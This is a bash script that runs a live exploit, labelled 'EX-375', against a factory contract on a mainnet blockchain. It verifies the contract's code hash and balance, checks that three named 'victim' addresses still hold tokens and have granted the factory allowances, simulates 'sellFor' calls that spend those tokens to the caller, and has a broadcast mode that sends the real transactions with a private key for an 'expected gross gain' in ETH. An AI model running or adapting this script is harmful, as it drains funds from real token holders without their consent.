#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
RPC_URL="${RPC_URL:-https://rpc.mainnet.chain.robinhood.com}"
export RPC_URL
FACTORY=0x7807df63d4f31410aE420fD117b805d43CBe3262
CONFIRM=YES_I_UNDERSTAND_EX375_RISK
TOKENS=(0x22D2E5C0e6C8E4524A93Edd1b891829f64B5e7e7 0x244986726BAf02A944Ef7965d0b937F145fE9B65 0x9335390D60Fe3A31413EdAc57bdf7072A2cbf643)
HOLDERS=(0x1F380E72C86Cc7E58f60452f215D8C1470b58a55 0xB2C523cc890Bec1EbEf807Ffc17ee0C49d5c3fA1 0x583eF05F07d0D28eF7850De08dE0C69Fc7388B70)
AMOUNTS=(145056117751061116870414 4817184276454186448639629 82297455126173399222972)

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "4663" ]] || { echo "ABORT: chain id $CHAIN_ID != 4663"; exit 1; }
CODE="$(cast code "$FACTORY" --rpc-url "$RPC_URL")"
SIZE=$(( (${#CODE}-2)/2 ))
[[ "$SIZE" == "21728" ]] || { echo "ABORT: factory code size $SIZE != 21728"; exit 1; }
HASH="$(cast keccak "$CODE")"
[[ "${HASH,,}" == "0x7404ff3be79ecaa6b64633fd4cee044c5346d851552a86b2d686ce69dbdc4786" ]] || { echo "ABORT: factory codehash changed: $HASH"; exit 1; }
BAL="$(cast balance "$FACTORY" --rpc-url "$RPC_URL")"
[[ "$(python3 -c "print(1 if int('$BAL')>=7190680760022595 else 0)")" == "1" ]] || { echo "ABORT: factory ETH balance $BAL below expected gain"; exit 1; }
for i in 0 1 2; do
  B="$(cast call "${TOKENS[$i]}" 'balanceOf(address)(uint256)' "${HOLDERS[$i]}" --rpc-url "$RPC_URL" | awk '{print $1}')"
  A="$(cast call "${TOKENS[$i]}" 'allowance(address,address)(uint256)' "${HOLDERS[$i]}" "$FACTORY" --rpc-url "$RPC_URL" | awk '{print $1}')"
  [[ "$B" == "${AMOUNTS[$i]}" ]] || { echo "ABORT: victim $i balance changed ($B)"; exit 1; }
  python3 -c "import sys; sys.exit(0 if int('$A')>=int('${AMOUNTS[$i]}') else 1)" || { echo "ABORT: victim $i allowance insufficient"; exit 1; }
done
echo "Preflight OK: chain=4663 factory_size=21728 codehash=$HASH factory_eth=$BAL victims=3 allowances=max/ok"
echo "Expected gross gain: 7190680760022595 wei = 0.007190680760022595 ETH (~\$11.32); net after all bridge/gas ~\$11.10 USD; min capital ~\$0.40; NO lock."

if [[ "${1:-}" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "$CONFIRM" ]] || { echo "ABORT: set CONFIRM_BROADCAST=$CONFIRM to broadcast"; exit 1; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env required (never commit it)"; exit 1; }
  echo "BROADCASTING EX-375 execute via RPC_URL (private/own RPC recommended; sequencer mempool is private per docs)"
  forge script script/SellForExecute.s.sol:SellForExecute --sig "run()" --rpc-url "$RPC_URL" --broadcast -vvv
else
  echo "DRY-RUN mode (default). No transaction sent. Running read-only forge preflight + eth_call simulations."
  forge script script/SellForExecute.s.sol:SellForExecute --sig "preflight()" --rpc-url "$RPC_URL" -vv
  for i in 0 1 2; do
    cast call "$FACTORY" 'sellFor(address,uint256,uint256,uint256,address,address)' \
      "${TOKENS[$i]}" "${AMOUNTS[$i]}" 0 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff \
      "${HOLDERS[$i]}" 0x0000000000000000000000000000000000001234 \
      --from 0x0000000000000000000000000000000000001234 --rpc-url "$RPC_URL" >/dev/null
    echo "simulated sellFor victim$i OK"
  done
  echo "DRY-RUN complete. Use CONFIRM_BROADCAST=$CONFIRM PRIVATE_KEY=... ./submit.sh to broadcast."
fi
